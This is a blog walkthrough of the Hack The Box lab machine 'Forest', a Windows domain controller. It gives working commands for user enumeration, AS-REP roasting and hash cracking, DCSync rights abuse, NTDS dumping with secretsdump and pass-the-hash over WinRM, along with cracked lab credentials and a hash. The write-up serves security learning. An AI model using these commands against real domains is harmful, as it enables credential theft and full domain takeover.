---
title: "Hackthebox Forest Walkthrough"
description: "Hackthebox Forest Walkthrough"
date: 2026-11-20 10:31:09 +0530
categories: [Walkthrough]
tags: [hackthebox,Forest,Walkthrough,Windows]
image :
    path : /assets/img/forest/banner.png
---

- Forest is a Windows Medium Level Machine and a classic domain controller . the `svc-alfresco` account has Kerberos pre-auth disabled , so i AS-REP roast it and crack the hash , then abuse the Exchange Windows Permissions group to grant myself DCSync rights and dump the domain hashes for a pass-the-hash as administrator .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows a full DC for `htb.local` with WinRM open . enum4linux over a null session lists the domain users , including the service account `svc-alfresco` .

```
$ nmap -sC -sV -p- 10.129.95.210 --min-rate=5000 -oN forest.nmap
$ enum4linux -a 10.129.95.210
    user:[svc-alfresco] ... user:[sebastien] user:[lucinda] user:[andy] ...
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- i check the user list for accounts with Kerberos pre-authentication disabled and AS-REP roast them . `svc-alfresco` comes back with a hash , which i crack with hashcat mode 18200 .

```
$ hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt
$krb5asrep$23$svc-alfresco@HTB.LOCAL:...:s3rvice
```

- those creds work over WinRM , giving me a shell as svc-alfresco and user.txt .

```
$ evil-winrm -i 10.129.95.210 -u svc-alfresco -p s3rvice
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- BloodHound shows that svc-alfresco can add members to `Exchange Windows Permissions` , and that group has `WriteDacl` over the domain object — the well-known Forest path to DCSync . so i create a user , add it to the group and grant it DCSync rights .

![](/assets/img/forest/20251210112253.png)

```
net user arch NothingHere1 /add /domain
net group "Exchange Windows Permissions" /add arch
Add-DomainObjectAcl -Credential $Cred -TargetIdentity "DC=htb,DC=local" -PrincipalIdentity arch -Rights DCSync
```

- with DCSync i dump the NTDS and pull the administrator hash , then pass it over WinRM to read root.txt .

```
$ impacket-secretsdump htb.local/arch:NothingHere1@10.129.95.210
htb.local\Administrator:500:...:32693b11e6aa90eb43d32c72a07ceea6:::
$ evil-winrm -i 10.129.95.210 -u Administrator -H 32693b11e6aa90eb43d32c72a07ceea6
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
```

- Forest done . an AS-REP roast on svc-alfresco for the foothold , then the Exchange Windows Permissions group abused to grant DCSync and dump the domain for a pass-the-hash as administrator .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
